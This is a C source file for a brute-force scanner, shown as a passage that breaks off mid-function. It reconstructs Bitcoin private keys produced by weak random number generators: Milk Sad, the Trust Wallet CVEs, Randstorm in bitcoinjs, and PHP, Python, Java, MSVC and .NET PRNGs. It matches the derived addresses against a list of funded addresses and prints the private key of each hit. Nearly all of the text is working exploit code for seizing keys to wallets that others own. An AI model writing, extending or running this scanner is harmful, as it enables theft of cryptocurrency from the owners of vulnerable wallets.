/* mtbip: scan a 32-bit seed space (Milk Sad / CVE-2023-39910 style) for
 * private keys whose derived addresses are funded.
 *
 * usage: mtbip <direct|masterkey|bip32|bip39> <start_seed> <count> [entropy_bytes]
 *
 *   direct    : privkey = 32 MT19937 bytes
 *   masterkey : privkey = HMAC-SHA512("Bitcoin seed", MT bytes)[:32] (bx ec-new)
 *   bip32     : seed = 32 MT bytes -> BIP32 -> m/44'|49'|84' /0'/0/0
 *   bip39     : MT bytes -> BIP39 mnemonic -> PBKDF2 -> BIP32 -> paths
 *
 * Target set: sorted 8-byte prefixes of funded hash160s (UNION_PFX), or the
 * legacy 20-byte sorted file (UNION_BIN). 8-byte prefixes have a false
 * positive rate of n/2^64 (~5e-13), so any hit is almost certainly real and
 * is verified exactly before printing.
 *
 * Output (tab separated): seed  path  privkey_hex  hash160_hex
 */
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <arpa/inet.h>
#include <openssl/sha.h>
#include <openssl/md5.h>
#include <openssl/ripemd.h>
#include <openssl/hmac.h>
#include <openssl/evp.h>
#include <secp256k1.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <unistd.h>
#ifdef _OPENMP
#include <omp.h>
#endif
#include "bip39_words.h"

/* ---------- MT19937 (std::mt19937 / init_genrand) ---------- */
static void mt_init(uint32_t *mt, uint32_t s) {
    mt[0] = s;
    for (int i = 1; i < 624; i++) mt[i] = 1812433253u * (mt[i-1] ^ (mt[i-1] >> 30)) + i;
}
static uint32_t mt_next(uint32_t *mt, int *mti) {
    if (*mti >= 624) {
        for (int i = 0; i < 624; i++) {
            uint32_t y = (mt[i] & 0x80000000u) | (mt[(i+1)%624] & 0x7fffffffu);
            mt[i] = mt[(i+397)%624] ^ (y >> 1) ^ ((y & 1) ? 0x9908b0dfu : 0);
        }
        *mti = 0;
    }
    uint32_t y = mt[(*mti)++];
    y ^= y >> 11; y ^= (y << 7) & 0x9d2c5680u; y ^= (y << 15) & 0xefc60000u; y ^= y >> 18;
    return y;
}
static void mt_bytes(uint32_t seed, unsigned char *out, int n) {
    uint32_t mt[624]; int mti = 624; mt_init(mt, seed);
    for (int i = 0; i < n; i++) out[i] = (unsigned char)(mt_next(mt, &mti) >> 24);
}
/* PHP mt_rand(0,255) byte, exact for PHP 5.2.1-7.0.33 ("MT_RAND_PHP"):
 * n = php_mt_rand()>>1; RAND_RANGE_BADSCALING -> 256*n/2^31 = n>>23. */
/* Exact PHP mt_rand() consumption used by PHPCoinAddress (2013):
 *   $privBin .= chr(mt_rand(0, $i ? 0xff : 0xfe));
 * PHP 5.2.1-7.0.33 ("MT_RAND_PHP") has the twist bug that uses loBit(u)
 * instead of loBit(v); PHP 7.1+ ("MT_RAND_MT19937") is the standard twist.
 * The range mapping is the legacy BADSCALING formula (double math, exact
 * here): old -> (255|256)*n/2^31 with n = out>>1; new -> out % 255 / out % 256.
 */
static inline uint32_t mt_temper(uint32_t y) {
    y ^= y >> 11; y ^= (y << 7) & 0x9d2c5680u; y ^= (y << 15) & 0xefc60000u; y ^= y >> 18;
    return y;
}
static void php_reload(uint32_t *mt, int old) {
    uint32_t *p = mt;
    for (int i = 624 - 397; i--; ++p) {
        uint32_t m = p[397], u = p[0], v = p[1];
        uint32_t mag = (old ? (0u - (u & 1u)) : (0u - (v & 1u))) & 0x9908b0dfu;
        *p = m ^ (((u & 0x80000000u) | (v & 0x7fffffffu)) >> 1) ^ mag;
    }
    for (int i = 397; --i; ++p) {
        uint32_t m = p[397 - 624], u = p[0], v = p[1];
        uint32_t mag = (old ? (0u - (u & 1u)) : (0u - (v & 1u))) & 0x9908b0dfu;
        *p = m ^ (((u & 0x80000000u) | (v & 0x7fffffffu)) >> 1) ^ mag;
    }
    {
        uint32_t m = p[397 - 624], u = p[0], v = mt[0];
        uint32_t mag = (old ? (0u - (u & 1u)) : (0u - (v & 1u))) & 0x9908b0dfu;
        *p = m ^ (((u & 0x80000000u) | (v & 0x7fffffffu)) >> 1) ^ mag;
    }
}
/* Fill n tempered 32-bit outputs of the PHP MT stream for `seed`. */
static void php_s1_stream(uint32_t seed, uint32_t *out, int n, int old) {
    uint32_t mt[624]; mt_init(mt, seed); php_reload(mt, old);
    for (int i = 0; i < n; i++) {
        if (i && i % 624 == 0) php_reload(mt, old);
        out[i] = mt_temper(mt[i % 624]);
    }
}
/* PHP mt_rand(0,255) normal byte, or mt_rand(0,254) for the first key byte. */
static inline unsigned char php_map_byte(uint32_t s1, int special, int old) {
    if (old) {
        uint32_t v = s1 >> 1;
        return (unsigned char)(special ? (((uint64_t)v * 255u) >> 31) : (v >> 23));
    }
    return (unsigned char)(special ? (s1 % 255u) : (s1 & 0xFFu));
}
/* 16/32-byte PHP entropy from mt_rand(0,255), PHP <=7.0 mapping. */
static void php_bytes(uint32_t seed, unsigned char *out, int n) {
    uint32_t s1[64];
    if (n > 64) n = 64;
    php_s1_stream(seed, s1, n, 1);
    for (int i = 0; i < n; i++) out[i] = php_map_byte(s1[i], 0, 1);
}
/* One PHPCoinAddress key at stream offset off (off is in mt_rand outputs). */
static void php_key_at(uint32_t seed, int off, unsigned char *out, int old) {
    uint32_t s1[512];
    if (off < 0 || off + 32 > 512) { memset(out, 0, 32); return; }
    php_s1_stream(seed, s1, off + 32, old);
    for (int j = 0; j < 32; j++) out[j] = php_map_byte(s1[off + j], j == 0, old);
}
/* Trust Wallet extension (CVE-2023-31290): byte = mt_next() & 0xFF. */
static void mt_bytes_low(uint32_t seed, unsigned char *out, int n) {
    uint32_t mt[624]; int mti = 624; mt_init(mt, seed);
    for (int i = 0; i < n; i++) out[i] = (unsigned char)(mt_next(mt, &mti) & 0xFF);
}
/* CPython random.seed(int) for a small int: init_by_array([seed]). */
static void mt_init_py(uint32_t *mt, uint32_t s) {
    uint32_t key[1]; key[0] = s;
    mt_init(mt, 19650218u);
    int i = 1, j = 0;
    for (int k = 624; k > 0; k--) {
        mt[i] = (mt[i] ^ ((mt[i-1] ^ (mt[i-1] >> 30)) * 1664525u)) + key[j] + (uint32_t)j;
        i++; j++;
        if (i >= 624) { mt[0] = mt[623]; i = 1; }
        if (j >= 1) j = 0;
    }
    for (int k = 623; k > 0; k--) {
        mt[i] = (mt[i] ^ ((mt[i-1] ^ (mt[i-1] >> 30)) * 1566083941u)) - (uint32_t)i;
        i++;
        if (i >= 624) { mt[0] = mt[623]; i = 1; }
    }
    mt[0] = 0x80000000u;
}
/* Python getrandbits(256): eight 32-bit outputs, little-endian words. */
static void py_bytes_words(uint32_t seed, unsigned char *out, int n) {
    uint32_t mt[624]; int mti = 624; mt_init_py(mt, seed);
    for (int i = 0; i < n / 4; i++) {
        uint32_t v = mt_next(mt, &mti);
        out[i*4+0] = (unsigned char)(v & 0xff);
        out[i*4+1] = (unsigned char)((v >> 8) & 0xff);
        out[i*4+2] = (unsigned char)((v >> 16) & 0xff);
        out[i*4+3] = (unsigned char)((v >> 24) & 0xff);
    }
}
/* random.randbytes(32) == getrandbits(256).to_bytes(32, "little"). */
static void py_bytes_randbytes(uint32_t seed, unsigned char *out, int n) {
    py_bytes_words(seed, out, n);
}
/* getrandbits(256).to_bytes(32, "big"). */
static void py_bytes_words_be(uint32_t seed, unsigned char *out, int n) {
    unsigned char t[32];
    py_bytes_words(seed, t, 32);
    for (int i = 0; i < n; i++) out[i] = t[n - 1 - i];
}
/* random.randint(0,255): getrandbits(8) with rejection. */
static void py_bytes_randint(uint32_t seed, unsigned char *out, int n) {
    uint32_t mt[624]; int mti = 624; mt_init_py(mt, seed);
    for (int i = 0; i < n; i++) {
        uint32_t r;
        do { r = mt_next(mt, &mti) >> 23; } while (r >= 256);
        out[i] = (unsigned char)r;
    }
}
/* int(random.random() * 256) per byte. */
static void py_bytes_random(uint32_t seed, unsigned char *out, int n) {
    uint32_t mt[624]; int mti = 624; mt_init_py(mt, seed);
    for (int i = 0; i < n; i++) {
        uint32_t a = mt_next(mt, &mti) >> 5, b = mt_next(mt, &mti) >> 6;
        double x = (a * 67108864.0 + b) / 9007199254740992.0;
        out[i] = (unsigned char)((int)(x * 256.0));
    }
}
/* PHP `$k |= mt_rand() << (31*i)` (or big-endian) used directly as key.
 * 8*31 = 248 bits < secp256k1 n, so no reduction needed. */
static void php31_key(uint32_t seed, unsigned char *out, int bigendian) {
    uint32_t mt[624]; int mti = 624; mt_init(mt, seed);
    unsigned char b[32]; memset(b, 0, 32);
    for (int i = 0; i < 8; i++) {
        uint32_t v = mt_next(mt, &mti) >> 1;   /* 31 bits */
        int shift = bigendian ? (7 - i) * 31 : i * 31;
        for (int j = 0; j < 31; j++)
            if ((v >> j) & 1) b[31 - (shift + j) / 8] |= (unsigned char)(1u << ((shift + j) % 8));
    }
    memcpy(out, b, 32);
}

/* ---------- Apple/BSD MINSTD rand() used by trezor-crypto random32() on iOS
 * (CVE-2024-23660, Trust Wallet).  rand() is Park-Miller MINSTD:
 *   x = mult*x mod (2^31-1)  via Schrage reduction; output = x.
 * random32() consumes four rand() calls; random_buffer() packs them
 * little-endian.  Variant A (trezor commit 2e528be) uses rand() % 0xFF;
 * variant B (commit 009850) uses rand() & 0xFF. */
static inline uint32_t lcg16807_next(uint32_t *st) {
    uint32_t x = *st ? *st : 123459876u;
    int64_t hi = (int64_t)x / 127773, lo = (int64_t)x % 127773;
    int64_t v = 16807 * lo - 2836 * hi;
    if (v < 0) v += 0x7fffffff;
    *st = (uint32_t)v;
    return (uint32_t)v;
}
static inline uint32_t lcg48271_next(uint32_t *st) {
    uint32_t x = *st ? *st : 123459876u;
    int64_t hi = (int64_t)x / 44488, lo = (int64_t)x % 44488;
    int64_t v = 48271 * lo - 3399 * hi;
    if (v < 0) v += 0x7fffffff;
    *st = (uint32_t)v;
    return (uint32_t)v;
}
static void lcg_bytes(uint32_t seed, int mult, int variantA, unsigned char *out, int n) {
    uint32_t st = seed ? seed : 123459876u, r = 0;
    for (int i = 0; i < n; i++) {
        if (i % 4 == 0) {
            uint32_t b[4];
            for (int k = 0; k < 4; k++) {
                uint32_t x = (mult == 48271) ? lcg48271_next(&st) : lcg16807_next(&st);
                b[k] = variantA ? (x % 0xFF) : (x & 0xFF);
            }
            r = b[0] | (b[1] << 8) | (b[2] << 16) | ((uint32_t)b[3] << 24);
        }
        out[i] = (unsigned char)((r >> ((i % 4) * 8)) & 0xFF);
    }
}

/* ---------- glibc / bionic random() TYPE_3 (additive feedback) ----------
 * The same trezor-crypto random32()/random_buffer() code on Android/Linux
 * would draw from rand() implemented over this generator. */
static void glibc_bytes(uint32_t seed, int variantA, unsigned char *out, int n) {
    uint32_t r[31]; int f = 3, rr = 0;
    r[0] = seed;
    for (int i = 1; i < 31; i++) {
        uint32_t x = r[i - 1];
        int64_t hi = (int64_t)x / 127773, lo = (int64_t)x % 127773;
        int64_t w = 16807 * lo - 2836 * hi;
        if (w < 0) w += 2147483647;
        r[i] = (uint32_t)w;
    }
    for (int k = 0; k < 310; k++) {
        uint32_t v = r[f] + r[rr]; r[f] = v; f = (f + 1) % 31; rr = (rr + 1) % 31;
    }
    uint32_t val = 0;
    for (int i = 0; i < n; i++) {
        if (i % 4 == 0) {
            uint32_t b[4];
            for (int k = 0; k < 4; k++) {
                uint32_t v = r[f] + r[rr]; r[f] = v; f = (f + 1) % 31; rr = (rr + 1) % 31;
                uint32_t res = v >> 1;
                b[k] = variantA ? (res % 0xFF) : (res & 0xFF);
            }
            val = b[0] | (b[1] << 8) | (b[2] << 16) | ((uint32_t)b[3] << 24);
        }
        out[i] = (unsigned char)((val >> ((i % 4) * 8)) & 0xFF);
    }
}

/* ---------- java.util.Random (48-bit LCG) seeded with a 32-bit time value.
 * nextBytes() consumes one next(32) per four output bytes, little-endian. */
static void java_bytes(uint32_t seed, unsigned char *out, int n) {
    uint64_t st = ((uint64_t)seed ^ 0x5DEECE66DULL) & ((1ULL << 48) - 1);
    int i = 0;
    while (i < n) {
        st = (st * 0x5DEECE66DULL + 0xBULL) & ((1ULL << 48) - 1);
        uint32_t rnd = (uint32_t)(st >> 16);
        for (int k = 0; k < 4 && i < n; k++) out[i++] = (unsigned char)((rnd >> (8 * k)) & 0xFF);
    }
}

/* ---------- Microsoft C runtime rand() (msvcrt/ucrt): srand(seed);
 * state = state*214013 + 2531011; rand() = (state>>16) & 0x7fff.
 * A key byte written as rand()&0xFF (== rand()%256) is (state>>16)&0xFF. */
static void msvc_bytes(uint32_t seed, unsigned char *out, int n) {
    uint32_t st = seed;
    for (int i = 0; i < n; i++) {
        st = st * 214013u + 2531011u;
        out[i] = (unsigned char)((st >> 16) & 0xFF);
    }
}

/* ---------- .NET System.Random (Knuth subtractive, .NET Framework / Core<6):
 * new Random(seed); NextBytes(b) fills b[i] = InternalSample() % 256. */
static void net_bytes(uint32_t seed, unsigned char *out, int n) {
    int32_t r[56];
    int32_t mj, mk;
    int32_t s = (int32_t)seed;
    int32_t sub = (s == (int32_t)0x80000000) ? 0x7fffffff : (s < 0 ? -s : s);
    mj = 161803398 - sub;   /* MSEED - abs(seed); mixing below uses MBIG */
    r[55] = mj;
    mk = 1;
    for (int i = 1; i < 55; i++) {
        int ii = (21 * i) % 55;
        r[ii] = mk;
        mk = mj - mk;
        if (mk < 0) mk += 0x7fffffff;
        mj = r[ii];
    }
    for (int k = 1; k < 5; k++) {
        for (int i = 1; i < 56; i++) {
            r[i] -= r[1 + (i + 30) % 55];
            if (r[i] < 0) r[i] += 0x7fffffff;
        }
    }
    int inext = 0, inextp = 21;
    for (int j = 0; j < n; j++) {
        if (++inext >= 56) inext = 1;
        if (++inextp >= 56) inextp = 1;
        int32_t ret = r[inext] - r[inextp];
        if (ret == 0x7fffffff) ret--;
        if (ret < 0) ret += 0x7fffffff;
        r[inext] = ret;
        out[j] = (unsigned char)((uint32_t)ret % 256u);
    }
}

/* ---------- hash helpers ---------- */
static void hash160(const unsigned char *d, size_t n, unsigned char *out) {
    unsigned char h[32]; SHA256(d, n, h); RIPEMD160(h, 32, out);
}
static void hmac512(const unsigned char *key, int klen, const unsigned char *d, int dlen, unsigned char *out) {
    static __thread HMAC_CTX *ctx = NULL;
    if (!ctx) ctx = HMAC_CTX_new();
    HMAC_Init_ex(ctx, key, klen, EVP_sha512(), NULL);
    HMAC_Update(ctx, d, dlen);
    unsigned int l; HMAC_Final(ctx, out, &l);
}

/* ---------- funded set ---------- */
#define BLOOM_BITS (1u << 30)
#define BLOOM_MASK (BLOOM_BITS - 1)
static uint64_t *g_bloom;
static uint64_t *g_bloom_tap;
static const unsigned char *g_tap;   /* sorted 32-byte x-only output keys */
static size_t g_ntap;
static const unsigned char *g_pfx;   /* sorted 8-byte prefixes */
static size_t g_npfx;
static const unsigned char *g_full;  /* sorted 20-byte hash160s (legacy) */
static size_t g_nfull;

static uint64_t splitmix64(uint64_t x) {
    x += 0x9e3779b97f4a7c15ULL;
    x = (x ^ (x >> 30)) * 0xbf58476d1ce4e5b9ULL;
    x = (x ^ (x >> 27)) * 0x94d049bb133111ebULL;
    return x ^ (x >> 31);
}
static inline void bloom_idx(const unsigned char *h, uint64_t *i0, uint64_t *i1) {
    uint64_t s; memcpy(&s, h, 8);
    uint64_t a = splitmix64(s), b = splitmix64(s ^ 0x9e3779b97f4a7c15ULL) | 1;
    *i0 = a & BLOOM_MASK; *i1 = b;
}
static void bloom_add(const unsigned char *h) {
    uint64_t i0, i1; bloom_idx(h, &i0, &i1);
    for (int k = 0; k < 3; k++) {
        uint64_t b = (i0 + (uint64_t)k * i1) & BLOOM_MASK;
        g_bloom[b >> 6] |= 1ULL << (b & 63);
    }
}
static inline int bloom_maybe(const unsigned char *h) {
    uint64_t i0, i1; bloom_idx(h, &i0, &i1);
    for (int k = 0; k < 3; k++) {
        uint64_t b = (i0 + (uint64_t)k * i1) & BLOOM_MASK;
        if (!(g_bloom[b >> 6] & (1ULL << (b & 63)))) return 0;
    }
    return 1;
}
/* exact check of the first 8 bytes against the sorted prefix array */
static int pfx_has(const unsigned char *h) {
    size_t lo = 0, hi = g_npfx;
    while (lo < hi) {
        size_t mid = (lo + hi) / 2;
        int c = memcmp(h, g_pfx + mid * 8, 8);
        if (c == 0) return 1;
        if (c < 0) hi = mid; else lo = mid + 1;
    }
    return 0;
}
static int set_has(const unsigned char *h) {
    if (!bloom_maybe(h)) return 0;
    if (g_pfx) return pfx_has(h);
    /* legacy full 20-byte exact check */
    size_t lo = 0, hi = g_nfull;
    while (lo < hi) {
        size_t mid = (lo + hi) / 2;
        int c = memcmp(h, g_full + mid * 20, 20);
        if (c == 0) return 1;
        if (c < 0) hi = mid; else lo = mid + 1;
    }
    return 0;
}

static void bloom_add_tap(const unsigned char *h) {
    uint64_t i0, i1; bloom_idx(h, &i0, &i1);
    for (int k = 0; k < 3; k++) {
        uint64_t b = (i0 + (uint64_t)k * i1) & BLOOM_MASK;
        g_bloom_tap[b >> 6] |= 1ULL << (b & 63);
    }
}
static inline int bloom_tap_maybe(const unsigned char *h) {
    uint64_t i0, i1; bloom_idx(h, &i0, &i1);
    for (int k = 0; k < 3; k++) {
        uint64_t b = (i0 + (uint64_t)k * i1) & BLOOM_MASK;
        if (!(g_bloom_tap[b >> 6] & (1ULL << (b & 63)))) return 0;
    }
    return 1;
}
static int tap_has(const unsigned char *h) {
    if (!g_tap) return 0;
    if (!bloom_tap_maybe(h)) return 0;
    size_t lo = 0, hi = g_ntap;
    while (lo < hi) {
        size_t mid = (lo + hi) / 2;
        int c = memcmp(h, g_tap + mid * 32, 32);
        if (c == 0) return 1;
        if (c < 0) hi = mid; else lo = mid + 1;
    }
    return 0;
}
static void tagged_hash(const char *tag, const unsigned char *msg, size_t n, unsigned char *out) {
    unsigned char th[32]; SHA256((const unsigned char*)tag, strlen(tag), th);
    SHA256_CTX c; SHA256_Init(&c);
    SHA256_Update(&c, th, 32); SHA256_Update(&c, th, 32);
    SHA256_Update(&c, msg, n); SHA256_Final(out, &c);
}
/* BIP341: Q = lift_x(P) + H_TapTweak(P)*G; also accept untweaked P. */
static int check_taproot(secp256k1_context *ctx, const unsigned char *xonly) {
    if (!g_tap) return 0;
    if (tap_has(xonly)) return 1;
    unsigned char t[32], ser[33], x33[33]; size_t pl = 33;
    tagged_hash("TapTweak", xonly, 32, t);
    x33[0] = 0x02; memcpy(x33 + 1, xonly, 32);
    secp256k1_pubkey pub;
    if (!secp256k1_ec_pubkey_parse(ctx, &pub, x33, 33)) return 0;
    if (!secp256k1_ec_pubkey_tweak_add(ctx, &pub, t)) return 0;
    if (!secp256k1_ec_pubkey_serialize(ctx, ser, &pl, &pub, SECP256K1_EC_COMPRESSED)) return 0;
    return tap_has(ser + 1);
}

/* ---------- BIP32 ---------- */
typedef struct { unsigned char k[32], c[32]; } node_t;
static void bip32_master(const unsigned char *seed, int slen, node_t *o) {
    unsigned char I[64]; hmac512((const unsigned char*)"Bitcoin seed", 12, seed, slen, I);
    memcpy(o->k, I, 32); memcpy(o->c, I + 32, 32);
}
static int ckd(secp256k1_context *ctx, const node_t *n, uint32_t i, int hard, node_t *o) {
    unsigned char data[37], I[64];
    if (hard) { data[0] = 0; memcpy(data + 1, n->k, 32); }
    else {
        secp256k1_pubkey pub; size_t pl = 33;
        if (!secp256k1_ec_pubkey_create(ctx, &pub, n->k)) return 0;
        secp256k1_ec_pubkey_serialize(ctx, data, &pl, &pub, SECP256K1_EC_COMPRESSED);
    }
    uint32_t be = htonl(i); memcpy(data + 33, &be, 4);
    hmac512(n->c, 32, data, 37, I);
    memcpy(o->k, n->k, 32);
    if (!secp256k1_ec_seckey_tweak_add(ctx, o->k, I)) return 0;
    memcpy(o->c, I + 32, 32);
    return 1;
}

static void hex(const unsigned char *d, int n, char *o) {
    static const char *x = "0123456789abcdef";
    for (int i = 0; i < n; i++) { o[2*i] = x[d[i] >> 4]; o[2*i+1] = x[d[i] & 15]; }
    o[2*n] = 0;
}

/* Base58Check for the "privkey = sha256(<public address>)" exploit:
 * build the P2PKH address string from a hash160, hash it, use as key. */
static const char B58A[] = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz";
static void b58enc(const unsigned char *data, int len, char *out) {
    int zeros = 0;
    while (zeros < len && data[zeros] == 0) zeros++;
    unsigned char b[64]; memcpy(b, data, len);
    char tmp[128]; int tlen = 0;
    int start = zeros;
    while (start < len) {
        int rem = 0;
        for (int i = start; i < len; i++) {
            int v = (rem << 8) + b[i];
            b[i] = (unsigned char)(v / 58);
            rem = v % 58;
        }
        tmp[tlen++] = B58A[rem];
        while (start < len && b[start] == 0) start++;
    }
    int p = 0;
    for (int i = 0; i < zeros; i++) out[p++] = '1';
    for (int i = tlen - 1; i >= 0; i--) out[p++] = tmp[i];
    out[p] = 0;
}
static void h160_to_p2pkh(const unsigned char *h, char *out, unsigned char ver) {
    unsigned char payload[25];
    payload[0] = ver;
    memcpy(payload + 1, h, 20);
    unsigned char chk[32];
    SHA256(payload, 21, chk); SHA256(chk, 32, chk);
    memcpy(payload + 21, chk, 4);
    b58enc(payload, 25, out);
}

/* =====================================================================
 * Randstorm: bitcoinjs-lib 0.1.3 JSBN SecureRandom fed by V8 3.20
 * Math.random().
 *
 * V8 3.20.17 src/v8.cc seed_random() draws the per-context MWC state
 * from libc random(); src/platform-win32.cc OS::SetUp() seeds the CRT
 * with srand((unsigned)TimeCurrentMillis()) once per process, and
 * random()==rand() there.  So state = first two MSVC rand() outputs
 * after srand(start_ms).  (Linux used Ticks()^pid, not wall clock.)
 *
 * JSBN fills a 256-byte pool from Math.floor(65536*Math.random())
 * (high byte then low), XORs Date.getTime() into pool[0..3] when the
 * pool is built and again into pool[4..7] at first getByte(), then
 * RC4s the pool.  getBigRandom(n) = BigInteger(256, rng).mod(n-1)+1
 * consumes 33 RC4 bytes and drops byte 0.  bitcoinjs 0.1.3 default
 * is uncompressed (ECKey.compressByDefault = false).
 * ===================================================================== */
static int g_rs_win = 1;          /* 1 = MSVC rand(), 0 = glibc random() */
static int g_rs_skiprand = 0;     /* rand()/random() draws to skip */
static int g_rs_skipmath = 0;     /* Math.random() draws to skip */
static uint32_t g_rs_d0 = 0;      /* pool-build time offset from seed */
static uint32_t g_rs_d1 = 0;      /* getByte time offset from seed */
/* 2-D sweep (rsjs2): for each s, t0 = s+d0 for d0 in [0,d0max],
 * t1 = t0+d1 (or s+d1 when t1rel==0) for d1 in [0,d1max]. */
static uint32_t g_rs_d0max = 0, g_rs_d1max = 0;
static uint32_t g_rs_d0min = 0, g_rs_d1min = 0;
/* Keystream offset: bitcoinjs' module-global SecureRandom streams RC4 bytes
 * across every ECKey() in a page session.  Each getBigRandom() consumes 33
 * bytes (32 + the zeroed top byte), so the k-th key of a session (1-based)
 * lives at offset 33*(k-1).  Validated against node 0.11.6 + real bitcoinjs
 * 0.1.3: keys 0..3 at offsets 0/33/66/99. */
static uint32_t g_rs_off = 0;
static int g_rs_t1rel = 1;
static uint64_t g_rs_cur_s = 0, g_rs_cur_t0 = 0, g_rs_cur_t1 = 0;
static uint64_t g_rs_base = 1393635661000ULL;
static int g_rs_tgt_on = 0;
static unsigned char g_rs_tgt[20];

static void rs_rc4(const unsigned char *key, int klen, unsigned char *out, int n) {
    unsigned char S[256];
    int i, j = 0;
    for (i = 0; i < 256; i++) S[i] = (unsigned char)i;
    for (i = 0; i < 256; i++) {
        j = (j + S[i] + key[i % klen]) & 255;
        unsigned char t = S[i]; S[i] = S[j]; S[j] = t;
    }
    i = 0; j = 0;
    for (int k = 0; k < n; k++) {
        i = (i + 1) & 255;
        j = (j + S[i]) & 255;
        unsigned char t = S[i]; S[i] = S[j]; S[j] = t;
        out[k] = S[(t + S[i]) & 255];
    }
}

static void rs_sub32(unsigned char *a, const unsigned char *b) {
    int borrow = 0;
    for (int i = 31; i >= 0; i--) {
        int d = (int)a[i] - (int)b[i] - borrow;
        if (d < 0) { d += 256; borrow = 1; } else borrow = 0;
        a[i] = (unsigned char)d;
    }
}

static void rs_glibc_state2(uint32_t seed, int skip, uint32_t *s0, uint32_t *s1) {
    uint32_t r[31]; int f = 3, rr = 0;
    r[0] = seed;
    for (int i = 1; i < 31; i++) {
        uint32_t x = r[i - 1];
        int64_t hi = (int64_t)x / 127773, lo = (int64_t)x % 127773;
        int64_t w = 16807 * lo - 2836 * hi;
        if (w < 0) w += 2147483647;
        r[i] = (uint32_t)w;
    }
    for (int k = 0; k < 310 + skip; k++) {
        uint32_t v = r[f] + r[rr]; r[f] = v;
        f = (f + 1) % 31; rr = (rr + 1) % 31;
    }
    { uint32_t v = r[f] + r[rr]; r[f] = v; f = (f + 1) % 31; rr = (rr + 1) % 31; *s0 = v >> 1; }
    { uint32_t v = r[f] + r[rr]; r[f] = v; f = (f + 1) % 31; rr = (rr + 1) % 31; *s1 = v >> 1; }
}

static void rs_fill(uint32_t seed, unsigned char *pool) {
    uint32_t s0, s1;
    if (g_rs_win == 2) {
        /* POSIX V8 3.20 never calls srandom(): glibc random() runs from its
         * default seed 1, so the pool is fixed and only T0/T1 vary. */
        rs_glibc_state2(1u, g_rs_skiprand, &s0, &s1);
    } else if (g_rs_win) {
        uint32_t st = seed;
        for (int i = 0; i < g_rs_skiprand; i++) st = st * 214013u + 2531011u;
        st = st * 214013u + 2531011u; s0 = (st >> 16) & 0x7fff;
        st = st * 214013u + 2531011u; s1 = (st >> 16) & 0x7fff;
    } else {
        rs_glibc_state2(seed, g_rs_skiprand, &s0, &s1);
    }
    int total = 128 + g_rs_skipmath;
    for (int k = 0; k < total; k++) {
        s0 = 18273u * (s0 & 0xFFFF) + (s0 >> 16);
        s1 = 36969u * (s1 & 0xFFFF) + (s1 >> 16);
        uint32_t v = (s0 << 14) + (s1 & 0x3FFFF);
        if (k >= g_rs_skipmath) {
            uint32_t t = (v >> 16) & 0xFFFF;
            int o = 2 * (k - g_rs_skipmath);
            pool[o] = (unsigned char)(t >> 8);
            pool[o + 1] = (unsigned char)(t & 0xFF);
        }
    }
}

static void rs_key_pt(const unsigned char *pool0, uint32_t t0, uint32_t t1,
                      unsigned char *out32) {
    static const unsigned char NM1[32] = {
        0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xfe,
        0xba,0xae,0xdc,0xe6,0xaf,0x48,0xa0,0x3b,0xbf,0xd2,0x5e,0x8c,0xd0,0x36,0x41,0x40
    };
    unsigned char pool[256], ks[256], v[32];
    uint32_t off = g_rs_off > 223 ? 223 : g_rs_off;
    memcpy(pool, pool0, 256);
    pool[0] ^= (unsigned char)(t0);       pool[1] ^= (unsigned char)(t0 >> 8);
    pool[2] ^= (unsigned char)(t0 >> 16); pool[3] ^= (unsigned char)(t0 >> 24);
    pool[4] ^= (unsigned char)(t1);       pool[5] ^= (unsigned char)(t1 >> 8);
    pool[6] ^= (unsigned char)(t1 >> 16); pool[7] ^= (unsigned char)(t1 >> 24);
    rs_rc4(pool, 256, ks, (int)(off + 33));
    memcpy(v, ks + off + 1, 32);
    if (memcmp(v, NM1, 32) >= 0) rs_sub32(v, NM1);
    for (int i = 31; i >= 0; i--) { if (++v[i]) break; }
    memcpy(out32, v, 32);
}

static void rs_key(uint64_t ts, unsigned char *out32) {
    unsigned char pool[256];
    rs_fill((uint32_t)ts, pool);
    rs_key_pt(pool, (uint32_t)ts + g_rs_d0, (uint32_t)ts + g_rs_d1, out32);
}

static void check_priv_rs(secp256k1_context *ctx, uint64_t ts, const unsigned char *k) {
    secp256k1_pubkey pub;
    if (!secp256k1_ec_pubkey_create(ctx, &pub, k)) return;
    for (int comp = 1; comp >= 0; comp--) {
        unsigned char ser[65], h[20]; size_t pl = comp ? 33 : 65;
        secp256k1_ec_pubkey_serialize(ctx, ser, &pl, &pub,
            comp ? SECP256K1_EC_COMPRESSED : SECP256K1_EC_UNCOMPRESSED);
        hash160(ser, pl, h);
        if (set_has(h) || (g_rs_tgt_on && memcmp(h, g_rs_tgt, 20) == 0)) {
            char kh[65], hh[41], tag[24];
            hex(k, 32, kh); hex(h, 20, hh);
            /* Keep the legacy tag for offset 0 so older drivers still parse
             * hits; append o<off> only for the multi-key offsets. */
            if (g_rs_d0max || g_rs_d1max) {
                if (g_rs_off) snprintf(tag, sizeof(tag), "rsjs2o%u%s", g_rs_off, comp ? "c" : "u");
                else          snprintf(tag, sizeof(tag), "rsjs2%s", comp ? "c" : "u");
            } else {
                if (g_rs_off) snprintf(tag, sizeof(tag), "rsjso%u%s", g_rs_off, comp ? "c" : "u");
                else          snprintf(tag, sizeof(tag), "rsjs%s", comp ? "c" : "u");
            }
            if (g_rs_d0max || g_rs_d1max)
                printf("%llu\t%llu\t%llu\t%s\t%s\t%s\n",
                       (unsigned long long)g_rs_cur_s,
                       (unsigned long long)g_rs_cur_t0,
                       (unsigned long long)g_rs_cur_t1, tag, kh, hh);
            else
                printf("%llu\t%s\t%s\t%s\n", (unsigned long long)ts, tag, kh, hh);
            fflush(stdout);
        }
    }
}

static void report(uint32_t seed, const char *path, const unsigned char *k, const unsigned char *h) {
    char kh[65], hh[41];
    hex(k, 32, kh); hex(h, 20, hh);
    printf("%u\t%s\t%s\t%s\n", seed, path, kh, hh);
    fflush(stdout);
}

static void check_priv(secp256k1_context *ctx, uint32_t seed, const char *tag, const unsigned char *k) {
    secp256k1_pubkey pub;
    if (!secp256k1_ec_pubkey_create(ctx, &pub, k)) return;
    for (int comp = 1; comp >= 0; comp--) {
        unsigned char ser[65], h[20]; size_t pl = comp ? 33 : 65;
        secp256k1_ec_pubkey_serialize(ctx, ser, &pl, &pub, comp ? SECP256K1_EC_COMPRESSED : SECP256K1_EC_UNCOMPRESSED);
        hash160(ser, pl, h);
        if (set_has(h)) report(seed, tag, k, h);
